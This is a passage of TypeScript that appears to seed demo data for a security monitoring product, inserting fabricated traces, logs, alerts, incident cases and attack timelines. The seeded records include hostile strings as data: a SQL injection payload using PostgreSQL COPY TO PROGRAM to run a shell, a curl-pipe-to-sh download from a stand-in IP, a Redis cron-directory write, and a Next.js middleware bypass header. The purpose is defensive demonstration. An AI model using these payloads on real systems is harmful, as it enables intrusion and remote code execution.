    body: `Accepted password for deploy from ${attackerSsh} port 49125 ssh2 after authentication failed burst`,
    attrs: {
      src_ip: attackerSsh,
      'user.name': 'deploy',
      'event.category': 'authentication',
      'event.outcome': 'success',
      'auth.method': 'password',
    },
  });

  // Attack Chain B (-14m): HTTP 500 SQLi error span -> child shell/egress log on api-gateway -> payments-db
  const tSqli = now - 14 * MIN;
  const sqliGwSpanId = detSpanId(1, 10);
  const sqliDbSpanId = detSpanId(1, 11);
  insertSpan({
    ts: tSqli,
    durMs: 390,
    traceId: sqliTraceId,
    spanId: sqliGwSpanId,
    service: 'api-gateway',
    operation: 'GET /api/v1/invoices',
    kind: 'SERVER',
    statusCode: 'ERROR',
    statusMsg: 'pq: unterminated quoted string at or near "\' OR 1=1--"',
    host: 'prod-app-01',
    attrs: {
      'http.method': 'GET',
      'http.target': "/api/v1/invoices?id=1'%20OR%201=1--;COPY%20(SELECT%201)%20TO%20PROGRAM%20'sh'",
      'http.status_code': '500',
      src_ip: '198.51.100.88',
      'db.system': 'postgresql',
      'db.name': 'payments-db',
      'db.error': 'syntax error / stacked query execution',
    },
    events: [
      {
        timestamp: tSqli + 320 * MS,
        name: 'exception',
        attrs: {
          'exception.type': 'PostgresSQLError',
          'db.error': 'unterminated quoted string',
        },
      },
    ],
  });
  insertSpan({
    ts: tSqli + 15 * MS,
    durMs: 360,
    traceId: sqliTraceId,
    spanId: sqliDbSpanId,
    parentSpanId: sqliGwSpanId,
    service: 'payments-db',
    operation: 'SELECT invoices',
    kind: 'CLIENT',
    statusCode: 'ERROR',
    statusMsg: 'SQL injection payload error',
    host: 'prod-app-01',
    attrs: {
      'http.status_code': '500',
      'db.system': 'postgresql',
      'db.name': 'payments-db',
      'db.statement': "SELECT * FROM invoices WHERE id = '1'' OR 1=1--'",
      'db.error': 'pq: syntax error',
    },
  });
  insertLog({
    ts: tSqli + 25 * MS,
    traceId: sqliTraceId,
    spanId: sqliDbSpanId,
    severity: 'ERROR',
    severityNum: 17,
    service: 'api-gateway',
    host: 'prod-app-01',
    body: `pq: unterminated quoted string in GET /api/v1/invoices from 198.51.100.88`,
    attrs: { src_ip: '198.51.100.88', 'http.status_code': '500', 'db.system': 'postgresql' },
  });
  insertLog({
    ts: tSqli + 600 * MS,
    traceId: sqliTraceId,
    spanId: sqliGwSpanId,
    severity: 'FATAL',
    severityNum: 21,
    service: 'api-gateway',
    host: 'prod-app-01',
    body: 'suspicious child shell spawned outbound connection: /bin/sh -c curl -fsSL http://203.0.113.99/stage2.sh | sh',
    attrs: {
      src_ip: '198.51.100.88',
      dst_ip: '203.0.113.99',
      dst_port: '4444',
      'process.name': 'sh',
      'process.parent': 'api-gateway',
      'process.command_line': '/bin/sh -c curl -fsSL http://203.0.113.99/stage2.sh | sh',
      'event.category': 'process',
      bytes_out: '482910',
    },
  });

  // Attack Chain C (-11m): Cloudflare WAF credential-stuffing burst
  const tCf = now - 11 * MIN;
  const stuffingAccounts = [
    'ceo@acme.io',
    'cfo@acme.io',
    'secops@acme.io',
    'devops@acme.io',
    'billing@acme.io',
    'support@acme.io',
    'hr@acme.io',
    'it-admin@acme.io',
  ];
  stuffingAccounts.forEach((acct, i) => {
    insertLog({
      ts: tCf + i * 15 * MS,
      severity: 'WARN',
      severityNum: 13,
      service: 'cloudflare-edge',
      host: 'app.siembox.com',
      body: `POST /api/v1/auth/login 403 WAF block (${acct})`,
      attrs: {
        src_ip: '203.0.113.77',
        'http.host': 'app.siembox.com',
        'http.method': 'POST',
        'http.target': '/api/v1/auth/login',
        'http.status_code': '403',
        'cf.ray_id': `8f000001${(i + 1).toString(16).padStart(8, '0')}`,
        'cf.waf_action': 'block',
        'waf.action': 'BLOCK',
        'waf.webacl': 'cloudflare-edge',
        'user.name': acct,
      },
    });
  });

  // Attack Chain D (-6m): Full-stack Next.js -> checkout-api -> Redis -> RDS -> C2 Beacon & Rogue TLS CA
  const tCmd = now - 6 * MIN;
  const nextWebSpanId = detSpanId(1, 20);
  const nestApiSpanId = detSpanId(1, 21);
  const redisSpanId = detSpanId(1, 22);
  const rdsSpanId = detSpanId(1, 23);
  const egressSpanId = detSpanId(1, 24);
  const tlsSpanId = detSpanId(1, 25);

  insertSpan({
    ts: tCmd,
    durMs: 40,
    traceId: commanderTraceId,
    spanId: nextWebSpanId,
    service: 'storefront-web',
    operation: 'GET /dashboard/admin',
    kind: 'SERVER',
    statusCode: 'ERROR',
    statusMsg: 'Next.js middleware bypass detected',
    host: 'ecs-web-01',
    attrs: {
      'deployment.environment': 'prod',
      'container.id': 'ecs-web-4a90b1',
      'container.image.name': '123456789012.dkr.ecr.eu-west-1.amazonaws.com/storefront-web',
      'container.image.digest': 'sha256:4a90b1c2d3e4f5061728394a5b6c7d8e',
      'http.method': 'GET',
      'http.host': 'app.acme-shop.internal',
      'http.target': '/dashboard/admin',
      'http.status_code': '403',
      src_ip: '198.51.100.140',
      'client.address': '198.51.100.140',
      'http.request.header.x_middleware_subrequest': 'middleware:middleware:middleware',
    },
  });
  insertSpan({
    ts: tCmd + 5 * MS,
    durMs: 25,
    traceId: commanderTraceId,
    spanId: nestApiSpanId,
    parentSpanId: nextWebSpanId,
    service: 'checkout-api',
    operation: 'PATCH /v1/merchants/members',
    kind: 'SERVER',
    statusCode: 'OK',
    host: 'ecs-api-01',
    attrs: {
      'deployment.environment': 'prod',
      'container.id': 'ecs-task-9f2a4c',
      'aws.ecs.task.arn': 'arn:aws:ecs:eu-west-1:123456789012:task/acme-prod/9f2a4c',
      'container.image.name': '123456789012.dkr.ecr.eu-west-1.amazonaws.com/checkout-api',
      'container.image.digest': 'sha256:deadbeef9f2a4c0188e1b2c3d4e5f601',
      'http.host': 'api.acme-shop.internal',
      'http.method': 'PATCH',
      'http.target': '/v1/merchants/members',
      'http.status_code': '200',
    },
  });
  insertSpan({
    ts: tCmd + 10 * MS,
    durMs: 5,
    traceId: commanderTraceId,
    spanId: redisSpanId,
    parentSpanId: nestApiSpanId,
    service: 'session-cache',
    operation: 'CONFIG SET',
    kind: 'CLIENT',
    statusCode: 'ERROR',
    statusMsg: 'ERR CONFIG SET disallowed in protected mode',
    host: 'redis-prod-01',
    attrs: {
      'db.system': 'redis',
      'db.name': 'session-cache',
      'db.statement': 'CONFIG SET dir /var/spool/cron',
    },
  });
  insertSpan({
    ts: tCmd + 16 * MS,
    durMs: 6,
    traceId: commanderTraceId,
    spanId: rdsSpanId,
    parentSpanId: nestApiSpanId,
    service: 'orders-db',
    operation: 'SELECT orders',
    kind: 'CLIENT',
    statusCode: 'OK',
    host: 'orders-prod.eu-west-1.rds.amazonaws.com',
    attrs: {
      'db.system': 'postgresql',
      'db.name': 'orders-db',
      'db.statement': 'SELECT * FROM orders WHERE tenant_id = $1',
    },
  });
  insertSpan({
    ts: tCmd + 23 * MS,
    durMs: 5,
    traceId: commanderTraceId,
    spanId: egressSpanId,
    parentSpanId: nestApiSpanId,
    service: 'checkout-api',
    operation: 'POST https://45.155.205.42/beacon',
    kind: 'CLIENT',
    statusCode: 'OK',
    host: 'ecs-api-01',
    attrs: {
      'deployment.environment': 'prod',
      'net.peer.name': '45.155.205.42',
      dst_ip: '45.155.205.42',
    },
  });
  insertSpan({
    ts: tCmd + 28 * MS,
    durMs: 6,
    traceId: commanderTraceId,
    spanId: tlsSpanId,
    parentSpanId: nestApiSpanId,
    service: 'checkout-api',
    operation: 'POST https://api.stripe.com/v1/charges',
    kind: 'CLIENT',
    statusCode: 'OK',
    host: 'ecs-api-01',
    attrs: {
      'deployment.environment': 'prod',
      'net.peer.name': 'api.stripe.com',
      'tls.issuer': 'CN=Rogue-Intermediate-CA',
    },
  });
  insertLog({
    ts: tCmd + 12 * MS,
    traceId: commanderTraceId,
    spanId: redisSpanId,
    severity: 'ERROR',
    severityNum: 17,
    service: 'checkout-api',
    host: 'ecs-api-01',
    body: 'Redis CONFIG SET dir /var/spool/cron rejected on session-cache during compromised merchant session',
    attrs: { src_ip: '198.51.100.140', 'db.system': 'redis', 'container.id': 'ecs-task-9f2a4c' },
  });
  insertLog({
    ts: tCmd + 20 * MS,
    traceId: commanderTraceId,
    spanId: nestApiSpanId,
    severity: 'WARN',
    severityNum: 13,
    service: 'checkout-api',
    host: 'ecs-api-01',
    body: 'AuthAuditHook: org_role_updated escalated VIEWER -> ADMIN',
    attrs: {
      activity_name: 'org_role_updated',
      'event.category': 'identity',
      role: 'ADMIN',
      previous_role: 'VIEWER',
      actor_id: 'usr_compromised_09',
      'user.name': 'usr_compromised_09',
      merchant_id: 'merch_enterprise_01',
    },
  });
  insertLog({
    ts: tCmd + 35 * MS,
    traceId: commanderTraceId,
    spanId: nextWebSpanId,
    severity: 'ERROR',
    severityNum: 17,
    service: 'storefront-web',
    host: 'ecs-web-01',
    body: 'Blocked spoofed x-middleware-subrequest admin probe from 198.51.100.140 (HTTP 403)',
    attrs: {
      src_ip: '198.51.100.140',
      'http.host': 'app.acme-shop.internal',
      'http.target': '/dashboard/admin',
      'http.status_code': '403',
    },
  });

  // AWS WAF OTP burst logs (-4m)
  const tWaf = now - 4 * MIN;
  for (let i = 0; i < 6; i++) {
    const targetHost = i % 2 === 0 ? 'app.acme-shop.internal' : 'api.acme-shop.internal';
    insertLog({
      ts: tWaf + i * 12 * MS,
      severity: 'WARN',
      severityNum: 13,
      service: 'aws-waf',
      host: 'prod-api-waf',
      body: 'AWS WAF BLOCK POST /v1/auth/otp/request (RateLimitAuthBurst)',
      attrs: {
        src_ip: '198.51.100.212',
        'waf.action': 'BLOCK',
        'aws.waf.action': 'BLOCK',
        'aws.waf.rule_id': 'RateLimitAuthBurst',
        'waf.webacl': 'prod-api-waf',
        'http.host': targetHost,
        'http.method': 'POST',
        'http.target': '/v1/auth/otp/request',
        'geo.country': 'RU',
      },
    });
  }

  // 7. Seed WAF Hourly Stats mapped directly to protected runtime services so Tactical Graph & Dossiers light up!
  // Place current bucket within the last few minutes (not floored to top-of-hour) so 1h Posture never drops at XX:00-XX:30.
  const curHourTs = now - 4 * MIN;
  const wafRows: Array<{ wafId: string; service: string; blocked: number; allowed: number }> = [
    { wafId: 'prod-api-waf', service: 'checkout-api', blocked: 14, allowed: 182 },
    { wafId: 'prod-api-waf', service: 'storefront-web', blocked: 9, allowed: 340 },
    { wafId: 'cloudflare-edge', service: 'api-gateway', blocked: 18, allowed: 512 },
  ];
  for (const wr of wafRows) {
    sql.exec(
      `INSERT INTO waf_hourly_stats (tenant_id, hour_ts, waf_id, service, blocked_count, allowed_count)
       VALUES (?, ?, ?, ?, ?, ?)`,
      DEMO_TENANT_ID,
      curHourTs,
      wr.wafId,
      wr.service,
      wr.blocked,
      wr.allowed
    );
  }

  // 8. Seed Metrics across the last 35 minutes (-35m .. -2m) so 1h MetricsView always keeps all 12 points + exemplars!
  const insertMetric = (m: {
    ts: number;
    name: string;
    kind: string;
    service: string;
    host: string;
    value: number;
    exTrace?: string;
    exSpan?: string;
    attrs?: Record<string, string>;
  }) => {
    sql.exec(
      `INSERT INTO metrics (
        tenant_id, timestamp, name, kind, service, host, value, exemplar_trace_id, exemplar_span_id, attrs
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`,
      DEMO_TENANT_ID,
      m.ts,
      m.name,
      m.kind,
      m.service,
      m.host,
      m.value,
      m.exTrace ?? '',
      m.exSpan ?? '',
      JSON.stringify(m.attrs ?? { env: 'prod' })
    );
  };

  const checkoutDurations = [24, 28, 31, 26, 33, 29, 36, 41, 148, 224, 58, 34];
  const storefrontDurations = [18, 21, 19, 24, 22, 27, 25, 39, 92, 68, 29, 23];
  const gatewayDurations = [15, 17, 19, 16, 21, 18, 24, 216, 390, 48, 22, 18];

  for (let i = 0; i < 12; i++) {
    const ts = now - (35 - i * 3) * MIN;
    insertMetric({
      ts,
      name: 'http.server.duration_ms',
      kind: 'histogram',
      service: 'checkout-api',
      host: 'ecs-api-01',
      value: checkoutDurations[i],
      exTrace: i === 9 ? commanderTraceId : undefined,
      exSpan: i === 9 ? nestApiSpanId : undefined,
    });
    insertMetric({
      ts,
      name: 'http.server.duration_ms',
      kind: 'histogram',
      service: 'storefront-web',
      host: 'ecs-web-01',
      value: storefrontDurations[i],
      exTrace: i === 8 ? commanderTraceId : undefined,
      exSpan: i === 8 ? nextWebSpanId : undefined,
    });
    insertMetric({
      ts,
      name: 'http.server.duration_ms',
      kind: 'histogram',
      service: 'api-gateway',
      host: 'prod-gw-01',
      value: gatewayDurations[i],
      exTrace: i === 8 ? sqliTraceId : undefined,
      exSpan: i === 8 ? sqliGwSpanId : undefined,
    });
    insertMetric({
      ts,
      name: 'system.cpu.utilization',
      kind: 'gauge',
      service: 'checkout-api',
      host: 'ecs-api-01',
      value: Number((0.36 + (i === 9 ? 0.42 : (i % 4) * 0.05)).toFixed(2)),
    });
    insertMetric({
      ts,
      name: 'system.cpu.utilization',
      kind: 'gauge',
      service: 'api-gateway',
      host: 'prod-gw-01',
      value: Number((0.28 + (i === 8 ? 0.38 : (i % 5) * 0.04)).toFixed(2)),
    });
    insertMetric({
      ts,
      name: 'siem.waf.blocked_requests',
      kind: 'counter',
      service: 'cloudflare-edge',
      host: 'app.siembox.com',
      value: i >= 8 ? 14 + (i - 8) * 3 : 2 + (i % 3),
    });
  }

  // 9. Seed Security Signals & Entity Risks
  const signals = [
    {
      id: 'demo-sig-c2-egress',
      ts: now - 6 * MIN,
      ruleId: 'siembox-anomaly-egress-first-seen',
      ruleTitle: 'Anomalous Outbound Egress Destination',
      severity: 'critical',
      dedupKey: 'anomaly:checkout-api:egress:45.155.205.42',
      status: 'escalated',
      tactics: ['Exfiltration', 'Command and Control'],
      techniques: ['T1041', 'T1071'],
      entityType: 'service',
      entityId: 'checkout-api',
      summary: 'checkout-api initiated first-seen C2 beacon to 45.155.205.42/beacon after role escalation',
      traceIds: [commanderTraceId],
      attrs: {
        signal_origin: 'behavioral_anomaly',
        service: 'checkout-api',
        baseline_scope: 'checkout-api',
        baseline_kind: 'egress_dest',
        baseline_value: '45.155.205.42',
        src_ip: '198.51.100.140',
      },
    },
    {
      id: 'demo-sig-rogue-tls',
      ts: now - 5 * MIN,
      ruleId: 'siembox-anomaly-tls-issuer-change',
      ruleTitle: 'Unexpected Upstream TLS CA Issuer',
      severity: 'high',
      dedupKey: 'anomaly:checkout-api:tls:Rogue-Intermediate-CA',
      status: 'open',
      tactics: ['Command and Control'],
      techniques: ['T1071'],
      entityType: 'service',
      entityId: 'checkout-api',
      summary: 'api.stripe.com connection observed with CN=Rogue-Intermediate-CA (expected DigiCert Global G2)',
      traceIds: [commanderTraceId],
      attrs: {
        signal_origin: 'behavioral_anomaly',
        service: 'checkout-api',
        baseline_scope: 'checkout-api',
        baseline_kind: 'tls_issuer',
        baseline_value: 'api.stripe.com|CN=Rogue-Intermediate-CA',
      },
    },
    {
      id: 'demo-sig-sqli-shell',
      ts: now - 14 * MIN,
      ruleId: 'sbx-runtime-critical-error',
      ruleTitle: 'SQLi Stacked Query -> Child Shell Spawn',
      severity: 'critical',
      dedupKey: 'fatal:api-gateway:sqli-shell',
      status: 'escalated',
      tactics: ['Initial Access', 'Impact'],
      techniques: ['T1190', 'T1499'],
      entityType: 'service',
      entityId: 'api-gateway',
      summary: 'HTTP 500 PostgreSQL stacked query triggered /bin/sh -c curl http://203.0.113.99/stage2.sh',
      traceIds: [sqliTraceId],
      attrs: { service: 'api-gateway', src_ip: '198.51.100.88' },
    },
    {
      id: 'demo-sig-cf-waf',
      ts: now - 11 * MIN,
      ruleId: 'sbx-waf-sqli-probe',
      ruleTitle: 'Edge WAF Credential Stuffing & Probe Block',
      severity: 'high',
      dedupKey: 'waf:cloudflare-edge:203.0.113.77',
      status: 'open',
      tactics: ['Initial Access'],
      techniques: ['T1190'],
      entityType: 'ip',
      entityId: '203.0.113.77',
      summary: '8 blocked login stuffing attempts against app.siembox.com from 203.0.113.77',
      traceIds: [],
      attrs: { service: 'api-gateway', src_ip: '203.0.113.77' },
    },
    {
      id: 'demo-sig-ssh-brute',
      ts: now - 22 * MIN,
      ruleId: 'sbx-auth-bruteforce',
      ruleTitle: 'Repeated Authentication Failure Burst -> SSH Success',
      severity: 'high',
      dedupKey: 'auth:sshd:198.51.100.42',
      status: 'triaging',
      tactics: ['Credential Access'],
      techniques: ['T1110'],
      entityType: 'ip',
      entityId: '198.51.100.42',
      summary: '10 failed SSH attempts followed by Accepted password for deploy on bastion-01',
      traceIds: [],
      attrs: { service: 'sshd', src_ip: '198.51.100.42' },
    },
    {
      id: 'demo-sig-aws-waf-otp',
      ts: now - 4 * MIN,
      ruleId: 'sbx-waf-sqli-probe',
      ruleTitle: 'AWS WAF OTP Rate-Limit Burst Blocked',
      severity: 'medium',
      dedupKey: 'waf:prod-api-waf:198.51.100.212',
      status: 'open',
      tactics: ['Initial Access'],
      techniques: ['T1190'],
      entityType: 'ip',
      entityId: '198.51.100.212',
      summary: 'RateLimitAuthBurst blocked POST /v1/auth/otp/request on api.acme-shop.internal',
      traceIds: [],
      attrs: { service: 'checkout-api', src_ip: '198.51.100.212' },
    },
    {
      id: 'demo-sig-secret-env',
      ts: now - 16 * MIN,
      ruleId: 'sbx-secret-exposure',
      ruleTitle: 'Credential or Secret Pattern in Telemetry',
      severity: 'low',
      dedupKey: 'secret:checkout-api',
      status: 'open',
      tactics: ['Credential Access'],
      techniques: ['T1552'],
      entityType: 'service',
      entityId: 'checkout-api',
      summary: 'Redacted Stripe key signature flagged in staging config scan telemetry',
      traceIds: [],
      attrs: { service: 'checkout-api' },
    },
  ];

  for (const s of signals) {
    sql.exec(
      `INSERT INTO security_signals (
        id, tenant_id, timestamp, rule_id, rule_title, severity, dedup_key, status,
        mitre_tactics, mitre_techniques, entity_type, entity_id, summary,
        matched_log_seqs, matched_trace_ids, attrs
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, '[]', ?, ?)`,
      s.id,
      DEMO_TENANT_ID,
      s.ts,
      s.ruleId,
      s.ruleTitle,
      s.severity,
      s.dedupKey,
      s.status,
      JSON.stringify(s.tactics),
      JSON.stringify(s.techniques),
      s.entityType,
      s.entityId,
      s.summary,
      JSON.stringify(s.traceIds),
      JSON.stringify(s.attrs)
    );
  }

  const entities = [
    {
      type: 'service',
      id: 'checkout-api',
      score: 94,
      count: 4,
      lastSeen: now - 4 * MIN,
      rules: ['siembox-anomaly-egress-first-seen', 'siembox-anomaly-tls-issuer-change', 'sbx-secret-exposure'],
    },
    {
      type: 'service',
      id: 'api-gateway',
      score: 88,
      count: 2,
      lastSeen: now - 11 * MIN,
      rules: ['sbx-runtime-critical-error', 'sbx-waf-sqli-probe'],
    },
    {
      type: 'ip',
      id: '198.51.100.140',
      score: 85,
      count: 2,
      lastSeen: now - 6 * MIN,
      rules: ['siembox-anomaly-egress-first-seen'],
    },
    {
      type: 'ip',
      id: '198.51.100.88',
      score: 79,
      count: 2,
      lastSeen: now - 14 * MIN,
      rules: ['sbx-runtime-critical-error'],
    },
    {
      type: 'ip',
      id: '198.51.100.42',
      score: 68,
      count: 2,
      lastSeen: now - 22 * MIN,
      rules: ['sbx-auth-bruteforce'],
    },
    {
      type: 'ip',
      id: '203.0.113.77',
      score: 52,
      count: 1,
      lastSeen: now - 11 * MIN,
      rules: ['sbx-waf-sqli-probe'],
    },
  ];
  for (const e of entities) {
    sql.exec(
      `INSERT INTO entity_risks (
        tenant_id, entity_type, entity_id, score, signal_count, last_seen_ts, recent_rules, updated_at
      ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)`,
      DEMO_TENANT_ID,
      e.type,
      e.id,
      e.score,
      e.count,
      e.lastSeen,
      JSON.stringify(e.rules),
      e.lastSeen
    );
  }

  // 10. Seed Attack Stories & Incident Cases linking real Finding IDs, Signal IDs, and Trace IDs
  const insertedFindings = sql.exec<{
    id: string;
    rule_id: string;
    service: string;
    file_path: string;
    start_line: number;
  }>(
    `SELECT id, rule_id, service, file_path, start_line FROM scan_findings WHERE tenant_id = ?`,
    DEMO_TENANT_ID
  );
  const findByRule = (ruleId: string) =>
    insertedFindings.find((f) => f.rule_id.toLowerCase().includes(ruleId.toLowerCase()));

  const fCheckoutSast = findByRule('raw-sql-orders');
  const fCheckoutCve = findByRule('CVE-2022-23529');
  const fNextBypass = findByRule('cve-2025-29927-nextjs-bypass') ?? findByRule('CVE-2025-29927');
  const fGatewaySast = findByRule('string-formatted-query');
  const fOrdersRds = findByRule('rds_instance_no_public_access');

  const checkoutTimeline: StoryEvent[] = [
    {
      timestamp: now - 18 * MIN,
      kind: 'finding',
      label: '[CONTAINER] jsonwebtoken@8.5.1 CRITICAL CVE-2022-23529 on drifted container ecs-task-9f2a4c',
      detail: 'Running digest sha256:deadbeef9f2a4c differs from passing CI digest sha256:7f31a92c4019',
      service: 'checkout-api',
      finding_id: fCheckoutCve?.id,
    },
    {
      timestamp: now - 12 * MIN,
      kind: 'finding',
      label: '[SAST] Unsanitized orderId interpolated into Prisma $queryRawUnsafe',
      detail: 'apps/checkout-api/src/orders/orders.controller.ts:142 (semgrep)',
      service: 'checkout-api',
      finding_id: fCheckoutSast?.id,
      file_path: fCheckoutSast?.file_path || 'apps/checkout-api/src/orders/orders.controller.ts',
      start_line: fCheckoutSast?.start_line || 142,
    },
    {
      timestamp: tCmd,
      kind: 'trace',
      label: 'Next.js x-middleware-subrequest auth bypass probe -> PATCH /v1/merchants/members',
      detail: '198.51.100.140 probed /dashboard/admin then escalated usr_compromised_09 VIEWER -> ADMIN',
      service: 'storefront-web',
      entity: '198.51.100.140',
      trace_id: commanderTraceId,
      span_id: nextWebSpanId,
    },
    {
      timestamp: tCmd + 10 * MS,
      kind: 'trace',
      label: 'Redis CONFIG SET dir /var/spool/cron attempted on session-cache',
      detail: 'Compromised checkout-api worker issued unauthorized Redis configuration mutation',
      service: 'session-cache',
      trace_id: commanderTraceId,
      span_id: redisSpanId,
    },
    {
      timestamp: tCmd + 23 * MS,
      kind: 'signal',
      label: 'First-seen C2 egress beacon to 45.155.205.42 & Rogue TLS Intermediate CA',
      detail: 'checkout-api beaconed to 45.155.205.42 and observed CN=Rogue-Intermediate-CA on api.stripe.com',
      service: 'checkout-api',
      entity: 'checkout-api',
      trace_id: commanderTraceId,
      span_id: egressSpanId,
    },
  ];

  const gatewayTimeline: StoryEvent[] = [
    {
      timestamp: now - 20 * MIN,
      kind: 'finding',
      label: '[SAST] SQL query built via fmt.Sprintf allows stacked query execution',
      detail: 'apps/api-gateway/internal/invoices/handler.go:68 (semgrep)',
      service: 'api-gateway',
      finding_id: fGatewaySast?.id,
      file_path: fGatewaySast?.file_path || 'apps/api-gateway/internal/invoices/handler.go',
      start_line: fGatewaySast?.start_line || 68,
    },
    {
      timestamp: tSqli,
      kind: 'trace',
      label: 'HTTP 500 SQLi stacked query on GET /api/v1/invoices',
      detail: "COPY (SELECT 1) TO PROGRAM 'sh' triggered PostgresSQLError on payments-db",
      service: 'api-gateway',
      entity: '198.51.100.88',
      trace_id: sqliTraceId,
      span_id: sqliGwSpanId,
    },
    {
      timestamp: tSqli + 600 * MS,
      kind: 'signal',
      label: 'Child shell /bin/sh spawned outbound curl to 203.0.113.99:4444',
      detail: '482.9 KB outbound transfer following stacked SQLi execution',
      service: 'api-gateway',
      entity: 'api-gateway',
      trace_id: sqliTraceId,
      span_id: sqliGwSpanId,
    },
  ];

  const bruteTimeline: StoryEvent[] = [
    {
      timestamp: tSsh,
      kind: 'signal',
      label: '10 failed SSH logins followed by Accepted password for deploy on bastion-01',
      detail: 'Actor 198.51.100.42 brute-forced root/admin/deploy credentials',
      service: 'storefront-web',
      entity: '198.51.100.42',
    },
    {
      timestamp: now - 10 * MIN,
      kind: 'finding',
      label: '[DAST] Next.js x-middleware-subrequest Auth Bypass confirmed live',
      detail: 'POST https://app.acme-shop.internal/api/v1/orders (nuclei)',
      service: 'storefront-web',
      finding_id: fNextBypass?.id,
    },
  ];

  sql.exec(
    `INSERT INTO cases (
      id, tenant_id, title, description, severity, status, assignee,
      signal_ids, log_seqs, trace_ids, ioc_tags, created_at, updated_at
    ) VALUES (?, ?, ?, ?, 'critical', 'investigating', 'priya.patel@acme-shop.example', ?, '[]', ?, ?, ?, ?)`,
    'demo-case-checkout-01',
    DEMO_TENANT_ID,
    'checkout-api Drifted Container Compromise & Anomalous C2 Beacon',
    'Correlated Next.js middleware bypass probe -> merchant role escalation -> Redis CONFIG SET -> C2 beacon to 45.155.205.42 on drifted container ecs-task-9f2a4c (CVE-2022-23529).',
    JSON.stringify(['demo-sig-c2-egress', 'demo-sig-rogue-tls']),
    JSON.stringify([commanderTraceId]),
    JSON.stringify(['ip:198.51.100.140', '45.155.205.42', 'CVE-2022-23529']),
    now - 18 * MIN,
    now - 4 * MIN
  );
  sql.exec(
    `INSERT INTO cases (
      id, tenant_id, title, description, severity, status, assignee,
      signal_ids, log_seqs, trace_ids, ioc_tags, created_at, updated_at
    ) VALUES (?, ?, ?, ?, 'high', 'open', 'marcus.chen@acme-shop.example', ?, '[]', ?, ?, ?, ?)`,
    'demo-case-gateway-02',
    DEMO_TENANT_ID,
    'api-gateway Stacked SQLi Shell Execution (203.0.113.99)',
    'PostgreSQL COPY TO PROGRAM payload executed /bin/sh stage2 download on prod-app-01.',
    JSON.stringify(['demo-sig-sqli-shell', 'demo-sig-cf-waf']),
    JSON.stringify([sqliTraceId]),
    JSON.stringify(['ip:198.51.100.88', '203.0.113.99', 'CWE-89']),
    now - 13 * MIN,
    now - 5 * MIN
  );

  sql.exec(
    `INSERT INTO case_comments (id, case_id, tenant_id, author, body, kind, created_at)
     VALUES ('demo-cmt-01', 'demo-case-checkout-01', ?, 'secops-triage-bot', ?, 'note', ?)`,
    DEMO_TENANT_ID,
    'Automated MCP triage correlated drifted image sha256:deadbeef9f2a4c (CVE-2022-23529) with anomalous egress 45.155.205.42 and rogue TLS CA on api.stripe.com.',
    now - 15 * MIN
  );
  sql.exec(
    `INSERT INTO case_comments (id, case_id, tenant_id, author, body, kind, created_at)
     VALUES ('demo-cmt-02', 'demo-case-checkout-01', ?, 'priya.patel@acme-shop.example', ?, 'note', ?)`,
    DEMO_TENANT_ID,
    'Isolating ECS task 9f2a4c and rolling forward to scanned digest sha256:7f31a92c4019e8b12a880019c4d2e01a; rotating Stripe keys.',
    now - 4 * MIN
  );
  sql.exec(
    `INSERT INTO case_comments (id, case_id, tenant_id, author, body, kind, created_at)
     VALUES ('demo-cmt-03', 'demo-case-gateway-02', ?, 'marcus.chen@acme-shop.example', ?, 'note', ?)`,
    DEMO_TENANT_ID,
    'Blocked 198.51.100.88 and 203.0.113.99 at edge WAF; patching parameterized query in apps/api-gateway/internal/invoices/handler.go:68.',
    now - 5 * MIN
  );

  const stories = [
    {
      id: 'demo-story-checkout-compromise',
      clusterKey: 'auto:svc:checkout-api',
      title: 'Drifted checkout-api Compromise: Auth Bypass -> Role Escalation -> Redis RCE & C2 Beacon',
      severity: 'critical',
      status: 'investigating',
      primaryActor: 'ip:198.51.100.140',
      services: ['checkout-api', 'storefront-web', 'session-cache', 'orders-db'],
      assets: ['service:checkout-api', 'service:storefront-web', 'datastore:orders-db'],
      tactics: ['Initial Access', 'Credential Access', 'Exfiltration', 'Command and Control'],
      techniques: ['T1190', 'T1552', 'T1041', 'T1071'],
      signalIds: ['demo-sig-c2-egress', 'demo-sig-rogue-tls', 'demo-sig-aws-waf-otp'],
      traceIds: [commanderTraceId],
      findingIds: [fCheckoutCve?.id, fCheckoutSast?.id, fOrdersRds?.id].filter(Boolean) as string[],
      timeline: checkoutTimeline,
      signalCount: 5,
      firstSeen: now - 18 * MIN,
      lastSeen: now - 4 * MIN,
      caseId: 'demo-case-checkout-01',
    },
    {
      id: 'demo-story-gateway-sqli',
      clusterKey: 'auto:svc:api-gateway',
      title: 'api-gateway Stacked SQLi -> Shell Spawn & Outbound Stage2 Payload',
      severity: 'critical',
      status: 'open',
      primaryActor: 'ip:198.51.100.88',
      services: ['api-gateway', 'payments-db'],
      assets: ['service:api-gateway', 'datastore:payments-db'],
      tactics: ['Initial Access', 'Impact'],
      techniques: ['T1190', 'T1499'],
      signalIds: ['demo-sig-sqli-shell', 'demo-sig-cf-waf'],
      traceIds: [sqliTraceId],
      findingIds: [fGatewaySast?.id].filter(Boolean) as string[],
      timeline: gatewayTimeline,
      signalCount: 3,
      firstSeen: now - 20 * MIN,
      lastSeen: now - 11 * MIN,
      caseId: 'demo-case-gateway-02',
    },
    {
      id: 'demo-story-edge-bruteforce',
      clusterKey: 'auto:svc:storefront-web',
      title: 'Next.js CVE-2025-29927 Live DAST Bypass & SSH Brute-Force Chain',
      severity: 'high',
      status: 'open',
      primaryActor: 'ip:198.51.100.42',
      services: ['storefront-web'],
      assets: ['service:storefront-web'],
      tactics: ['Initial Access', 'Credential Access'],
      techniques: ['T1190', 'T1110'],
      signalIds: ['demo-sig-ssh-brute'],
      traceIds: [commanderTraceId],
      findingIds: [fNextBypass?.id].filter(Boolean) as string[],
      timeline: bruteTimeline,
      signalCount: 2,
      firstSeen: now - 22 * MIN,
      lastSeen: now - 10 * MIN,
      caseId: '',
    },
  ];
  for (const st of stories) {
    sql.exec(
      `INSERT INTO attack_stories (
        id, tenant_id, cluster_key, title, severity, status, suppressed_until,
        primary_actor, affected_services, affected_assets, mitre_tactics, mitre_techniques,
        signal_ids, trace_ids, finding_ids, timeline, signal_count, first_seen_ts, last_seen_ts, case_id
      ) VALUES (?, ?, ?, ?, ?, ?, 0, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`,
      st.id,
      DEMO_TENANT_ID,
      st.clusterKey,
      st.title,
      st.severity,
      st.status,
      st.primaryActor,
